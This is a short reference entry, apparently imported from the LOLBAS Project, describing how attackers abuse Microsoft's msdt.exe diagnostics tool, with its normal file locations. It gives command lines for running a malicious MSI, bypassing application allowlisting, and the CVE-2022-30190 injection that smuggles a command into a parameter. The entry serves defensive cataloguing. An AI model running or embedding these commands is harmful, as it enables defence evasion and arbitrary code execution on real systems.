---
title: "Msdt.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, awl-bypass, execute]
---
# Msdt.exe

Microsoft diagnostics tool

## How attackers use it
- **Execute** (T1218): Executes the Microsoft Diagnostics Tool and executes the malicious .MSI referenced in the .xml file.
  `msdt.exe -path C:\WINDOWS\diagnostics\index\PCWDiagnostic.xml -af {PATH_ABSOLUTE:.xml} /skip TRUE`
- **AWL Bypass** (T1218): Executes the Microsoft Diagnostics Tool and executes the malicious .MSI referenced in the .xml file.
  `msdt.exe -path C:\WINDOWS\diagnostics\index\PCWDiagnostic.xml -af {PATH_ABSOLUTE:.xml} /skip TRUE`
- **AWL Bypass** (T1202): Executes arbitrary commands using the Microsoft Diagnostics Tool and leveraging the "PCWDiagnostic" module (CVE-2022-30190). Note that this specific technique will not work on a patched system with the June 2022 Windows Security update.
  `msdt.exe /id PCWDiagnostic /skip force /param "IT_LaunchMethod=ContextMenu IT_BrowseForFile=/../../$(calc).exe"`

## Normal locations
- `C:\Windows\System32\Msdt.exe`
- `C:\Windows\SysWOW64\Msdt.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
